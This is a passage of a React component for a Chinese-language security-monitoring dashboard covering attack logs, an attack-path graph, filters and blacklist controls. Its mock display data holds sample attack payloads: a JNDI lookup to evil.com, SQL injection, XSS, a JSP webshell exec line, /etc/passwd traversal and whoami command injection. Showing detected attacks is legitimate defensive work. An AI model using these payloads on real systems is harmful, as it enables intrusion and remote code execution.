    const [expandedNodes, setExpandedNodes] = useState<Set<string>>(new Set(['current-attack', 'other-attacks']));

    // 切换节点展开/折叠状态
    const toggleNode = useCallback((nodeId: string) => {
        setExpandedNodes(prev => {
            const newSet = new Set(prev);
            if (newSet.has(nodeId)) {
                newSet.delete(nodeId);
            } else {
                newSet.add(nodeId);
            }
            return newSet;
        });
    }, []);

    // 生成 ReactFlow 节点和边
    const getFlowData = useCallback((customIp?: string) => {
        const nodes: FlowNode[] = [];
        const edges: Edge[] = [];

        const nodeSpacing = 100; // 增加节点间距
        const payloadSpacing = 150; // payload之间的间距，确保卡片不重叠

        // 第一层：攻击IP
        const attackIp = customIp || selectedLog?.attackIp || '未知IP';

        // 威胁类型数据
        const threatTypes = [
            { name: 'SQL注入', payload: `id=1' OR '1'='1`, highlight: `' OR '1'='1` },
            { name: 'XSS攻击', payload: `<script>alert('XSS')</script>`, highlight: `<script>alert('XSS')</script>` },
            { name: 'WebShell', payload: `<%Runtime.getRuntime().exec("cmd");%>`, highlight: `Runtime.getRuntime().exec("cmd")` },
            { name: '文件包含', payload: `file=../../../../etc/passwd`, highlight: `../../../../etc/passwd` },
        ];

        // 其他攻击的IP数据
        const otherIps = [
            { ip: '103.56.200.30', count: 3 },
            { ip: '45.128.10.50', count: 2 },
            { ip: '192.168.2.100', count: 4 },
        ];

        // 计算本次攻击分支的高度
        let currentAttackHeight = 0;
        if (expandedNodes.has('current-attack')) {
            if (expandedNodes.has('current-threat-type')) {
                if (expandedNodes.has('current-target-ip')) {
                    currentAttackHeight = 2 * payloadSpacing; // 2个payload
                } else {
                    currentAttackHeight = 0; // 只有IP节点
                }
            } else {
                currentAttackHeight = 0; // 只有威胁类型节点
            }
        }


        // 第二层位置计算
        const currentAttackY = 100;
        const otherAttacksY = currentAttackY + Math.max(currentAttackHeight, 100) + 150;
        const attackIpY = (currentAttackY + otherAttacksY) / 2;

        // 第一层：攻击IP
        nodes.push({
            id: 'attack-ip',
            type: 'expandable',
            position: { x: 50, y: attackIpY },
            data: {
                label: attackIp,
                level: 0,
                isExpanded: false,
                children: [],
            },
        });

        // ===== 本次攻击分支 =====
        nodes.push({
            id: 'current-attack',
            type: 'expandable',
            position: { x: 300, y: currentAttackY },
            data: {
                label: '本次攻击',
                level: 1,
                isExpanded: expandedNodes.has('current-attack'),
                children: [{ id: 'current' }],
                onToggle: () => toggleNode('current-attack'),
            },
        });

        edges.push({
            id: 'e-attack-current',
            source: 'attack-ip',
            target: 'current-attack',
            animated: true,
        });

        // 本次攻击展开：被攻击IP
        if (expandedNodes.has('current-attack')) {
            const targetIp = selectedLog?.targetIp || '未知IP';
            const threatType = selectedLog?.intelTypes?.[0] || '未知威胁类型';

            nodes.push({
                id: 'current-target-ip',
                type: 'expandable',
                position: { x: 600, y: currentAttackY },
                data: {
                    label: targetIp,
                    level: 2,
                    isExpanded: expandedNodes.has('current-target-ip'),
                    children: [{ id: 'threat-type' }],
                    onToggle: () => toggleNode('current-target-ip'),
                },
            });

            edges.push({
                id: 'e-current-target',
                source: 'current-attack',
                target: 'current-target-ip',
                animated: true,
            });

            // 被攻击IP展开：威胁类型
            if (expandedNodes.has('current-target-ip')) {
                nodes.push({
                    id: 'current-threat-type',
                    type: 'expandable',
                    position: { x: 900, y: currentAttackY },
                    data: {
                        label: `${threatType}（2）`,
                        level: 3,
                        isExpanded: expandedNodes.has('current-threat-type'),
                        children: [{ id: 'payload1' }, { id: 'payload2' }],
                        onToggle: () => toggleNode('current-threat-type'),
                    },
                });

                edges.push({
                    id: 'e-target-threat',
                    source: 'current-target-ip',
                    target: 'current-threat-type',
                    animated: true,
                });

                // 威胁类型展开：2个Payload
                if (expandedNodes.has('current-threat-type')) {
                    const payload1Y = currentAttackY - payloadSpacing / 2;
                    const payload2Y = currentAttackY + payloadSpacing / 2;

                    // Payload 1
                    const payload1Text = `cmd=\${jndi:ldap://evil.com/exploit}`;
                    const highlight1 = `\${jndi:ldap://evil.com/exploit}`;
                    const parts1 = payload1Text.split(highlight1);

                    const payload1Label = (
                        <div style={{ textAlign: 'left', minWidth: '200px' }}>
                            <div style={{ fontWeight: 'bold', marginBottom: '8px', borderBottom: '1px solid #eee', paddingBottom: '4px' }}>
                                {threatType}: 漏洞利用CVE-2021-22005
                            </div>
                            <div style={{ fontFamily: 'monospace', fontSize: '12px', wordBreak: 'break-all' }}>
                                <div style={{ color: '#666', marginBottom: '2px' }}>Payload:</div>
                                {parts1[0]}
                                <span style={{ backgroundColor: '#fff566', color: '#000', padding: '0 2px' }}>{highlight1}</span>
                                {parts1[1]}
                            </div>
                        </div>
                    );

                    nodes.push({
                        id: 'current-payload-1',
                        type: 'expandable',
                        position: { x: 1200, y: payload1Y },
                        data: {
                            label: payload1Label,
                            level: 4,
                            isExpanded: false,
                            children: [],
                        },
                    });

                    edges.push({
                        id: 'e-threat-payload1',
                        source: 'current-threat-type',
                        target: 'current-payload-1',
                        type: 'smoothstep',
                        animated: true,
                    });

                    // Payload 2
                    const payload2Text = `command=test%20%26%26%20whoami%26%26%20echo%20%22vulnerable%22`;
                    const highlight2 = `whoami%26%26%20echo%20%22vulnerable%22`;
                    const parts2 = payload2Text.split(highlight2);

                    const payload2Label = (
                        <div style={{ textAlign: 'left', minWidth: '200px' }}>
                            <div style={{ fontWeight: 'bold', marginBottom: '8px', borderBottom: '1px solid #eee', paddingBottom: '4px' }}>
                                {threatType}: 请求中包含高危OS命令下载与网络请求特征,如:wget,ping,curl
                            </div>
                            <div style={{ fontFamily: 'monospace', fontSize: '12px', wordBreak: 'break-all' }}>
                                <div style={{ color: '#666', marginBottom: '2px' }}>Payload:</div>
                                {parts2[0]}
                                <span style={{ backgroundColor: '#fff566', color: '#000', padding: '0 2px' }}>{highlight2}</span>
                            </div>
                        </div>
                    );

                    nodes.push({
                        id: 'current-payload-2',
                        type: 'expandable',
                        position: { x: 1200, y: payload2Y },
                        data: {
                            label: payload2Label,
                            level: 4,
                            isExpanded: false,
                            children: [],
                        },
                    });

                    edges.push({
                        id: 'e-threat-payload2',
                        source: 'current-threat-type',
                        target: 'current-payload-2',
                        type: 'smoothstep',
                        animated: true,
                    });
                }
            }
        }

        // ===== 其他攻击分支 =====
        nodes.push({
            id: 'other-attacks',
            type: 'expandable',
            position: { x: 300, y: otherAttacksY },
            data: {
                label: '其他攻击',
                level: 1,
                isExpanded: expandedNodes.has('other-attacks'),
                children: [{ id: 'other1' }, { id: 'other2' }, { id: 'other3' }],
                onToggle: () => toggleNode('other-attacks'),
            },
        });

        edges.push({
            id: 'e-attack-other',
            source: 'attack-ip',
            target: 'other-attacks',
            animated: true,
        });

        // 其他攻击展开：多个IP
        if (expandedNodes.has('other-attacks')) {
            // 先计算所有展开的威胁类型节点
            let currentY = otherAttacksY;
            const ipStartYPositions: number[] = [];

            // 第一遍：计算每个IP分支需要的空间
            otherIps.forEach((ipData, ipIndex) => {
                const ipNodeId = `other-ip-${ipIndex}`;
                const isIpExpanded = expandedNodes.has(ipNodeId);

                if (isIpExpanded) {
                    // 计算该IP下所有威胁类型需要的总高度
                    const threatCount = ipData.count;
                    const branchHeight = (threatCount - 1) * nodeSpacing;
                    ipStartYPositions.push(currentY - branchHeight / 2);
                    currentY += branchHeight + nodeSpacing; // 添加分支间距
                } else {
                    ipStartYPositions.push(currentY);
                    currentY += nodeSpacing;
                }
            });

            // 计算其他攻击节点应该居中的位置
            const firstIpY = ipStartYPositions[0];
            const lastIpY = ipStartYPositions[ipStartYPositions.length - 1];
            const otherAttacksCenterY = (firstIpY + lastIpY) / 2;

            // 更新其他攻击节点的位置
            const otherAttacksNode = nodes.find(n => n.id === 'other-attacks');
            if (otherAttacksNode) {
                otherAttacksNode.position.y = otherAttacksCenterY;
            }

            // 第二遍：创建IP节点和子节点
            otherIps.forEach((ipData, ipIndex) => {
                const ipNodeId = `other-ip-${ipIndex}`;
                const ipY = ipStartYPositions[ipIndex];

                nodes.push({
                    id: ipNodeId,
                    type: 'expandable',
                    position: { x: 600, y: ipY },
                    data: {
                        label: `${ipData.ip}（${ipData.count}）`,
                        level: 2,
                        isExpanded: expandedNodes.has(ipNodeId),
                        children: Array(ipData.count).fill({ id: 'threat' }),
                        onToggle: () => toggleNode(ipNodeId),
                    },
                });

                edges.push({
                    id: `e-other-${ipNodeId}`,
                    source: 'other-attacks',
                    target: ipNodeId,
                    animated: true,
                });

                // IP展开：威胁类型
                if (expandedNodes.has(ipNodeId)) {
                    const threatCount = ipData.count;
                    const threatsStartY = ipY - (threatCount - 1) * nodeSpacing / 2;

                    for (let i = 0; i < threatCount; i++) {
                        const threat = threatTypes[i % threatTypes.length];
                        const threatY = threatsStartY + i * nodeSpacing;
                        const threatNodeId = `${ipNodeId}-threat-${i}`;

                        nodes.push({
                            id: threatNodeId,
                            type: 'expandable',
                            position: { x: 900, y: threatY },
                            data: {
                                label: threat.name,
                                level: 3,
                                isExpanded: expandedNodes.has(threatNodeId),
                                children: [{ id: 'payload' }],
                                onToggle: () => toggleNode(threatNodeId),
                            },
                        });

                        edges.push({
                            id: `e-${ipNodeId}-${threatNodeId}`,
                            source: ipNodeId,
                            target: threatNodeId,
                            animated: true,
                        });

                        // 威胁类型展开：Payload
                        if (expandedNodes.has(threatNodeId)) {
                            const parts = threat.payload.split(threat.highlight);
                            const payloadLabel = (
                                <div style={{ textAlign: 'left', minWidth: '200px' }}>
                                    <div style={{ fontWeight: 'bold', marginBottom: '8px', borderBottom: '1px solid #eee', paddingBottom: '4px' }}>
                                        {threat.name}: 攻击特征检测
                                    </div>
                                    <div style={{ fontFamily: 'monospace', fontSize: '12px', wordBreak: 'break-all' }}>
                                        <div style={{ color: '#666', marginBottom: '2px' }}>Payload:</div>
                                        {parts[0]}
                                        <span style={{ backgroundColor: '#fff566', color: '#000', padding: '0 2px' }}>{threat.highlight}</span>
                                        {parts[1] || ''}
                                    </div>
                                </div>
                            );

                            nodes.push({
                                id: `${threatNodeId}-payload`,
                                type: 'expandable',
                                position: { x: 1200, y: threatY },
                                data: {
                                    label: payloadLabel,
                                    level: 4,
                                    isExpanded: false,
                                    children: [],
                                },
                            });

                            edges.push({
                                id: `e-${threatNodeId}-payload`,
                                source: threatNodeId,
                                target: `${threatNodeId}-payload`,
                                type: 'smoothstep',
                                animated: true,
                            });
                        }
                    }
                }
            });
        }

        return { nodes, edges };
    }, [expandedNodes, toggleNode, selectedLog]);

    const locationOptions = [
        {
            value: 'world',
            label: '世界',
            children: [
                { value: 'usa', label: '美国' },
                { value: 'uk', label: '英国' },
                { value: 'france', label: '法国' },
                { value: 'germany', label: '德国' },
                { value: 'italy', label: '意大利' },
                { value: 'spain', label: '西班牙' },
                { value: 'portugal', label: '葡萄牙' },
                { value: 'greece', label: '希腊' },
                { value: 'turkey', label: '土耳其' },
                { value: 'australia', label: '澳大利亚' },
                { value: 'canada', label: '加拿大' },
                { value: 'brazil', label: '巴西' },
                { value: 'argentina', label: '阿根廷' },
                { value: 'chile', label: '智利' },
                { value: 'peru', label: '秘鲁' },
                // ... 其他国家
            ]
        },
        {
            value: 'china',
            label: '中国',
            children: [
                { value: 'beijing', label: '北京' },
                { value: 'shanghai', label: '上海' },
                { value: 'guangzhou', label: '广州' },
                // ... 其他城市
            ]
        },
        {
            value: 'foreign',
            label: '国外',
            children: [
                { value: 'usa', label: '美国' },
                { value: 'uk', label: '英国' },
                { value: 'france', label: '法国' },
                { value: 'germany', label: '德国' },
                { value: 'italy', label: '意大利' },
                { value: 'spain', label: '西班牙' },
                { value: 'portugal', label: '葡萄牙' },
                { value: 'greece', label: '希腊' },
                { value: 'turkey', label: '土耳其' },
                { value: 'australia', label: '澳大利亚' },
                { value: 'canada', label: '加拿大' },
                { value: 'brazil', label: '巴西' },
                { value: 'argentina', label: '阿根廷' },
                { value: 'chile', label: '智利' },
                { value: 'peru', label: '秘鲁' },
                // ... 其他国家
            ]
        }
    ];

    // 工具函数
    const toggleModal = (key: keyof typeof modalState) => {
        setModalState(prev => ({ ...prev, [key]: !prev[key] }));
    };

    const addToFavorites = (ip: string, type: 'attack' | 'target') => {
        if (favoriteIps.includes(ip)) {
            // 如果已收藏，则取消收藏
            setFavoriteIps(prev => prev.filter(item => item !== ip));
            message.info('已取消收藏');
        } else {
            // 如果未收藏，则添加收藏
            setFavoriteIps(prev => [...prev, ip]);
            message.success('IP已添加到收藏夹');
        }

        // 更新localStorage
        const savedIps = JSON.parse(localStorage.getItem('favoriteIps') || '[]');
        const newSavedIps = favoriteIps.includes(ip)
            ? savedIps.filter((item: any) => item.ip !== ip)
            : [...savedIps, { ip, type, key: ip }];
        localStorage.setItem('favoriteIps', JSON.stringify(newSavedIps));
    };

    const filterData = useMemo(() => {
        return (data: any[]) => {
            return data.filter(item => {
                // 攻击次数范围筛选
                if (filterValues.attackCountMin !== undefined && item.attackCount < filterValues.attackCountMin) {
                    return false;
                }
                if (filterValues.attackCountMax !== undefined && item.attackCount > filterValues.attackCountMax) {
                    return false;
                }

                const matchesFilter = (key: keyof FilterValues) => {
                    if (key === 'attackCountMin' || key === 'attackCountMax') return true; // 已单独处理
                    if (!filterValues[key]) return true;
                    // 告警分类的"全部"选项不过滤
                    if (key === 'alertLevel' && filterValues[key] === '全部') return true;
                    if (Array.isArray(filterValues[key])) {
                        return (filterValues[key] as string[]).includes(item[key]);
                    }
                    return item[key]?.toLowerCase().includes((filterValues[key] as string).toLowerCase());
                };

                return Object.keys(filterValues).every(key =>
                    key === 'location'
                        ? !filterValues.location?.length || matchesLocation(item.location, filterValues.location)
                        : matchesFilter(key as keyof FilterValues)
                );
            });
        };
    }, [filterValues]);

    const matchesLocation = (location: string, filterLocation: string[]) => {
        const [category, specific] = filterLocation;
        if (category === 'world') {
            return true;
        } else if (category === 'china') {
            return location === specific;
        } else if (category === 'foreign') {
            return location === specific;
        }
        return false;
    };

    const getTableColumns = (
        addToFavorites: (ip: string, type: 'attack' | 'target') => void,
        setSelectedLog: (log: any) => void,
        setIsDetailVisible: (visible: boolean) => void
    ) => {
        const renderIpColumn = (ip: string, type: 'attack' | 'target') => (
            <div style={{ display: 'flex', alignItems: 'center', width: '100%' }}>
                <Button
                    type="link"
                    style={{ padding: 0, minWidth: 32, marginRight: 8 }}
                    icon={favoriteIps.includes(ip) ? <StarFilled style={{ color: '#faad14' }} /> : <StarOutlined />}
                    onClick={(e) => {
                        e.stopPropagation();
                        addToFavorites(ip, type);
                    }}
                />
                <Typography.Link
                    copyable
                    style={{ width: type === 'attack' ? 160 : 180 }}
                    ellipsis
                    onClick={() => {
                        const route = type === 'attack' ? '/attack-ip-analysis' : '/attacked-ip-analysis';
                        window.location.href = `${route}?ip=${ip}`;
                    }}
                >
                    {ip}
                </Typography.Link>
            </div>
        );

        const levelConfig = {
            '高危': { color: '#f5222d', label: '高' },
            '中危': { color: '#faad14', label: '中' },
            '低危': { color: '#52c41a', label: '低' },
        };

        return [
            {
                title: '最近攻击时间',
                dataIndex: 'lastAttackTime',
                width: 180,
                sorter: (a: AttackLog, b: AttackLog) => dayjs(a.lastAttackTime).unix() - dayjs(b.lastAttackTime).unix(),
            },
            {
                title: '风险级别',
                dataIndex: 'threatLevel',
                width: 120,
                sorter: (a: AttackLog, b: AttackLog) => {
                    const levelOrder: { [key: string]: number } = { '高危': 3, '中危': 2, '低危': 1 };
                    return (levelOrder[a.threatLevel] || 0) - (levelOrder[b.threatLevel] || 0);
                },
                render: (text: string) => {
                    const config = levelConfig[text as keyof typeof levelConfig] || levelConfig['低危'];
                    return (
                        <div style={{ display: 'flex', alignItems: 'center', gap: '4px' }}>
                            <RiAedFill size={24} color={config.color} />
                            <span style={{ color: config.color }}>{config.label}</span>
                        </div>
                    );
                },
            },
            {
                title: '威胁类型',
                dataIndex: 'intelTypes',
                width: 240,
                render: (types: string[], record: AttackLog) => {
                    const isExpanded = expandedIntelTypes.has(record.key);
                    const toggleExpand = (e: React.MouseEvent) => {
                        e.stopPropagation();
                        setExpandedIntelTypes(prev => {
                            const newSet = new Set(prev);
                            if (newSet.has(record.key)) {
                                newSet.delete(record.key);
                            } else {
                                newSet.add(record.key);
                            }
                            return newSet;
                        });
                    };

                    if (!types || types.length === 0) {
                        return '-';
                    }

                    if (types.length === 1) {
                        return <Tag color="geekblue" bordered={false}>{types[0]}</Tag>;
                    }

                    if (isExpanded) {
                        return (
                            <div style={{ display: 'flex', flexWrap: 'wrap', gap: '4px', alignItems: 'center' }}>
                                {types.map((type, index) => (
                                    <Tag key={index} color="geekblue" bordered={false}>{type}</Tag>
                                ))}
                                <Tag
                                    color="geekblue"
                                    bordered={false}
                                    style={{ cursor: 'pointer' }}
                                    onClick={toggleExpand}
                                >
                                    <ArrowUpOutlined />
                                </Tag>
                            </div>
                        );
                    }

                    return (
                        <Space size={4}>
                            <Tag color="geekblue" bordered={false}>{types[0]}</Tag>
                            <Tag
                                color="geekblue"
                                bordered={false}
                                style={{ cursor: 'pointer' }}
                                onClick={toggleExpand}
                            >
                                +{types.length - 1}
                            </Tag>
                        </Space>
                    );
                }
            },
            {
                title: (
                    <Space size={4}>
                        <span>攻击IP</span>
                        <Tooltip title="命中的威胁情报">
                            <ExclamationCircleOutlined style={{ color: 'rgba(0, 0, 0, 0.45)', cursor: 'pointer' }} />
                        </Tooltip>
                    </Space>
                ),
                dataIndex: 'attackIp',
                width: 220,
                render: (ip: string) => renderIpColumn(ip, 'attack'),
            },
            {
                title: '归属地',
                dataIndex: 'location',
                width: 160,
                render: (text: string) => {
                    const country = text.split('|')[0].trim();
                    const FlagComponent = getFlagComponent(country);
                    return (
                        <Space>
                            {FlagComponent && <FlagComponent style={{ width: 16 }} />}
                            {text}
                        </Space>
                    );
                }
            },
            {
                title: '被攻击IP',
                dataIndex: 'targetIp',
                width: 280,
                render: (text: string) => (
                    <div style={{ display: 'flex', alignItems: 'center', width: '100%' }}>
                        <Button
                            type="link"
                            style={{ padding: 0, minWidth: 32, marginRight: 8 }}
                            icon={favoriteIps.includes(text) ? <StarFilled style={{ color: '#faad14' }} /> : <StarOutlined />}
                            onClick={(e) => {
                                e.stopPropagation();
                                addToFavorites(text, 'target');
                            }}
                        />
                        <Space>
                            <Typography.Link
                                copyable
                                onClick={() => {
                                    window.location.href = `/attacked-ip-analysis?ip=${text}`;
                                }}
                            >
                                {text}
                            </Typography.Link>
                            <Tag color="blue" bordered={false}>内部资产</Tag>
                        </Space>
                    </div>
                )
            },
            {
                title: '攻击次数',
                dataIndex: 'attackCount',
                width: 100,
                sorter: (a: AttackLog, b: AttackLog) => a.attackCount - b.attackCount,
            },
            {
                title: (
                    <Space size={4}>
                        <span>攻击结果</span>
                        <Tooltip title={
                            <div>
                                <div>成功：检测到攻击请求已获得预期响应，表明攻击目标已达成。</div>
                                <div style={{ marginTop: 4 }}>尝试：检测到攻击请求但未发现明确的成功响应特征。</div>
                                <div style={{ marginTop: 4 }}>未知：无法判断攻击结果，可能因响应数据不完整或检测规则未覆盖。</div>
                            </div>
                        }>
                            <ExclamationCircleOutlined style={{ color: 'rgba(0, 0, 0, 0.45)', cursor: 'pointer' }} />
                        </Tooltip>
                    </Space>
                ),
                dataIndex: 'successCount',
                width: 120,
                render: (_: number, record: AttackLog) => {
                    if (record.threatLevel === '高危') {
                        return (
                            <Tag color="magenta" bordered={false} icon={<RiFocus2Line size={14} style={{ verticalAlign: 'middle', marginRight: 4, marginTop: -1 }} />}>
                                成功
                            </Tag>
                        );
                    } else if (record.threatLevel === '中危') {
                        return (
                            <Tag color="cyan" bordered={false} icon={<RiProhibited2Line size={14} style={{ verticalAlign: 'middle', marginRight: 4, marginTop: -1 }} />}>
                                尝试
                            </Tag>
                        );
                    } else {
                        return (
                            <Tag color="default" bordered={false} icon={<RiQuestionLine size={14} style={{ verticalAlign: 'middle', marginRight: 4, marginTop: -1 }} />}>
                                未知
                            </Tag>
                        );
                    }
                }
            },
            {
                title: '命中情报源',
                dataIndex: 'intelSource',
                width: 140,
            },
            {
                title: '操作',
                key: 'operation',
                fixed: 'right' as const,
                width: 80,
                render: (_: any, record: any) => (
                    <Button
                        type="link"
                        onClick={() => {
                            setDetailSourceTab('intelligence');
                            setSelectedLog(record);
                            setIsDetailVisible(true);
                        }}
                        style={{ padding: '4px 8px' }}
                    >
                        详情
                    </Button>
                ),
            }
        ];
    };

    // 事件处理函数
    const handleFilter = (values: FilterValues) => setFilterValues(values);
    const handleReset = () => {
        form.resetFields();
        setFilterValues({});
    };
    const handleAlertFilter = (values: FilterValues) => setAlertFilterValues(values);
    const handleAlertReset = () => {
        alertForm.resetFields();
        setAlertFilterValues({});
    };

    // 清空全部聚合分析数据
    const handleClearIntelligence = () => {
        Modal.confirm({
            title: '确认清空',
            icon: <ExclamationCircleOutlined />,
            content: '是否清空全部聚合分析数据？此操作不可恢复。',
            okText: '确认清空',
            okType: 'primary',
            cancelText: '取消',
            onOk() {
                setMockData([]);
                message.success('聚合分析数据已清空');
            },
        });
    };

    // 清空全部告警日志数据
    const handleClearAlert = () => {
        Modal.confirm({
            title: '确认清空',
            icon: <ExclamationCircleOutlined />,
            content: '是否清空全部告警日志数据？此操作不可恢复。',
            okText: '确认清空',
            okType: 'primary',
            cancelText: '取消',
            onOk() {
                setMockData([]);
                setAlertSelectedRows([]);
                message.success('告警日志数据已清空');
            },
        });
    };

    const saveToLocalStorage = (filters: SavedFilter[]) => {
        localStorage.setItem('attackLogsSavedFilters', JSON.stringify(filters));
        setSavedFilters(filters);
    };

    const handleSaveFilter = () => {
        const currentValues = activeMainTab === 'alert' ? alertForm.getFieldsValue() : form.getFieldsValue();
        if (Object.keys(currentValues).every(key => !currentValues[key])) {
            message.warning('请至少设置一个搜索条件');
            return;
        }

        const newFilter: SavedFilter = {
            id: Date.now().toString(),
            name: filterName,
            conditions: currentValues,
            createTime: new Date().toLocaleString()
        };

        saveToLocalStorage([...savedFilters, newFilter]);
        toggleModal('isFilterModalVisible');
        setFilterName('');
        message.success('搜索条件保存成功');
    };

    // 副作用
    useEffect(() => {
        const saved = localStorage.getItem('attackLogsSavedFilters');
        if (saved) {
            setSavedFilters(JSON.parse(saved));
        }
    }, []);

    useEffect(() => {
        const savedIps = JSON.parse(localStorage.getItem('favoriteIps') || '[]');
        setFavoriteIps(savedIps.map((item: any) => item.ip));
    }, []);

    // 在组件加载时生成一次数据并保存
    useEffect(() => {
        const data = generateMockData();
        const levelOrder = { '高危': 3, '中危': 2, '低危': 1 };
        data.sort((a, b) => (levelOrder[b.threatLevel as keyof typeof levelOrder] || 0) - (levelOrder[a.threatLevel as keyof typeof levelOrder] || 0));
        setMockData(data);
    }, []);

    // 获取数据
    const columns = getTableColumns(addToFavorites, setSelectedLog, () => toggleModal('isDetailVisible'));
    // 使用保存的mock数据而不是每次重新生成
    // const data = generateMockData(); // 删除这行
    // 筛选操作后的模拟数据
    const filteredData = filterData(mockData); // 使用保存的mockData
    const filteredAlertData = useMemo(() => {
        return mockData.filter(item => {
            const matchKey = (key: keyof FilterValues) => {
                const value = alertFilterValues[key];
                if (!value) return true;
                if (key === 'location') return true;
                if (Array.isArray(value)) return (value as string[]).includes((item as any)[key]);
                return String((item as any)[key] ?? '').toLowerCase().includes(String(value).toLowerCase());
            };

            const matchLocation = !alertFilterValues.location?.length || matchesLocation(item.location, alertFilterValues.location);
            const matchIntelType = !alertFilterValues.intelType || item.intelTypes?.some(type =>
                type.toLowerCase().includes(alertFilterValues.intelType!.toLowerCase())
            );
            const matchThreatLevel = !alertFilterValues.threatLevel || item.threatLevel.includes(alertFilterValues.threatLevel);

            return matchLocation &&
                matchIntelType &&
                matchThreatLevel &&
                matchKey('attackIp') &&
                matchKey('targetIp') &&
                matchKey('action') &&
                matchKey('intelSource');
        });
    }, [mockData, alertFilterValues]);

    const alertColumns = [
        {
            title: '告警时间',
            dataIndex: 'lastAttackTime',
            key: 'lastAttackTime',
            width: 180,
            sorter: (a: AttackLog, b: AttackLog) => dayjs(a.lastAttackTime).unix() - dayjs(b.lastAttackTime).unix(),
        },
        {
            title: (
                <Space size={4}>
                    <span>攻击IP</span>
                    <Tooltip title="命中的威胁情报">
                        <ExclamationCircleOutlined style={{ color: 'rgba(0, 0, 0, 0.45)', cursor: 'pointer' }} />
                    </Tooltip>
                </Space>
            ),
            dataIndex: 'attackIp',
            key: 'attackIp',
            width: 180,
            render: (text: string) => (
                <div style={{ display: 'flex', alignItems: 'center', width: '100%' }}>
                    <Button
                        type="link"
                        style={{ padding: 0, minWidth: 32, marginRight: 8 }}
                        icon={favoriteIps.includes(text) ? <StarFilled style={{ color: '#faad14' }} /> : <StarOutlined />}
                        onClick={(e) => {
                            e.stopPropagation();
                            addToFavorites(text, 'attack');
                        }}
                    />
                    <Typography.Link
                        copyable
                        onClick={() => {
                            window.location.href = `/attack-ip-analysis?ip=${text}`;
                        }}
                    >
                        {text}
                    </Typography.Link>
                </div>
            ),
        },
        {
            title: '归属地',
            dataIndex: 'location',
            key: 'location',
            width: 160,
            render: (text: string) => {
                const country = text.split('|')[0].trim();
                const FlagComponent = getFlagComponent(country);
                return (
                    <Space>
                        {FlagComponent && <FlagComponent style={{ width: 16 }} />}
                        {text}
                    </Space>
                );
            }
        },
        {
            title: '被攻击IP',
            dataIndex: 'targetIp',
            key: 'targetIp',
            width: 280,
            render: (text: string) => (
                <div style={{ display: 'flex', alignItems: 'center', width: '100%' }}>
                    <Button
                        type="link"
                        style={{ padding: 0, minWidth: 32, marginRight: 8 }}
                        icon={favoriteIps.includes(text) ? <StarFilled style={{ color: '#faad14' }} /> : <StarOutlined />}
                        onClick={(e) => {
                            e.stopPropagation();
                            addToFavorites(text, 'target');
                        }}
                    />
                    <Space>
                        <Typography.Link
                            copyable
                            onClick={() => {
                                window.location.href = `/attacked-ip-analysis?ip=${text}`;
                            }}
                        >
                            {text}
                        </Typography.Link>
                        <Tag color="blue" bordered={false}>内部资产</Tag>
                    </Space>
                </div>
            ),
        },
        {
            title: '被攻击端口',
            dataIndex: 'targetPort',
            key: 'targetPort',
            width: 120,
        },
        {
            title: '威胁类型',
            dataIndex: 'intelTypes',
            key: 'intelTypes',
            width: 180,
            render: (types: string[]) => <Tag color="geekblue" bordered={false}>{types?.[0] || '-'}</Tag>,
        },
        {
            title: '威胁等级',
            dataIndex: 'threatLevel',
            key: 'threatLevel',
            width: 120,
            render: (text: string) => (
                <Tag
                    bordered={false}
                    color={text === '高危' ? 'red' : text === '中危' ? 'orange' : 'green'}
                >
                    {text}
                </Tag>
            ),
        },
        {
            title: '处理动作',
            dataIndex: 'action',
            key: 'action',
            width: 120,
        },
        {
            title: '命中情报源',
            dataIndex: 'intelSource',
            key: 'intelSource',
            width: 140,
        },
        {
            title: '最近攻击单位',
            dataIndex: 'lastAttackUnit',
            key: 'lastAttackUnit',
            width: 160,
            render: (text: string) => text || '-',
        },
        {
            title: '操作',
            key: 'operation',
            fixed: 'right' as const,
            width: 80,
            render: (_: any, record: AttackLog) => (
                <Button
                    type="link"
                    onClick={() => {
                        setDetailSourceTab('alert');
                        setSelectedLog(record);
                        toggleModal('isDetailVisible');
                    }}
                    style={{ padding: '4px 8px' }}
                >
                    详情
                </Button>
            ),
        }
    ];

    // 添加时间单位常量
    const timeUnits: TimeUnit[] = [
        { label: '分钟', value: 'minute', multiplier: 60 },
        { label: '小时', value: 'hour', multiplier: 3600 },
        { label: '天', value: 'day', multiplier: 86400 },
        { label: '月', value: 'month', multiplier: 2592000 },
        { label: '永久', value: 'forever', multiplier: -1 }
    ];

    // 优化时间单位切换的处理函数
    const handleTimeUnitChange = useCallback((value: string | number) => {
        const newTimeUnit = value.toString();

        if (newTimeUnit === 'forever') {
            prevDurationRef.current = duration;
        } else if (timeUnit === 'forever') {
            prevDurationRef.current = duration;
        }

        setTimeUnit(newTimeUnit);
    }, [timeUnit, duration]);

    const handleConfirmAddToList = () => {
        const selectedUnit = timeUnits.find(unit => unit.value === timeUnit);
        let totalSeconds = 0;

        if (selectedUnit?.value === 'forever') {
            totalSeconds = -1;
        } else if (selectedUnit) {
            totalSeconds = duration * selectedUnit.multiplier;
        }

        message.success(`已将IP ${selectedLog?.attackIp} 添加到${listType === 'black' ? '黑' : '白'}名单，时长：${totalSeconds === -1 ? '永久' : `${duration}${selectedUnit?.label}`}`);
        setTimeModalVisible(false);
    };

    // 渲染函数
    const renderFilterForm = () => (
        <Form form={form} onFinish={handleFilter} style={{ marginBottom: 24 }}>
            <Row gutter={[16, 16]}>
                <Col span={6}>
                    <Form.Item name="quickSearch" style={{ marginBottom: 0 }}>
                        <LabelSelect
                            label="快捷搜索"
                            placeholder="请选择"
                        >
                        </LabelSelect>
                    </Form.Item>
                </Col>
                <Col span={6}>
                    <Form.Item name="threatLevel" style={{ marginBottom: 0 }}>
                        <LabelSelect
                            label="风险级别"
                            allowClear
                            placeholder="请选择风险级别"
                            options={FILTER_OPTIONS.threatLevel.map(item => ({ label: item, value: item }))}
                        />
                    </Form.Item>
                </Col>
                <Col span={6}>
                    <Form.Item name="intelType" style={{ marginBottom: 0 }}>
                        <LabelSelect
                            label="威胁类型"
                            allowClear
                            placeholder="请选择威胁类型"
                            options={FILTER_OPTIONS.intelType.map(item => ({ label: item, value: item }))}
                        />
                    </Form.Item>
                </Col>
                <Col span={6}>
                    <Form.Item name="attackIp" style={{ marginBottom: 0 }}>
                        <LabelInput
                            label="攻击IP"
                            placeholder="请输入攻击IP"
                            allowClear
                        />
                    </Form.Item>
                </Col>
                <Col span={6}>
                    <Form.Item name="location" style={{ marginBottom: 0 }}>
                        <LabelCascader
                            label="归属地"
                            options={locationOptions}
                            placeholder="请选择"
                        />
                    </Form.Item>
                </Col>
                <Col span={6}>
                    <Form.Item name="targetIp" style={{ marginBottom: 0 }}>
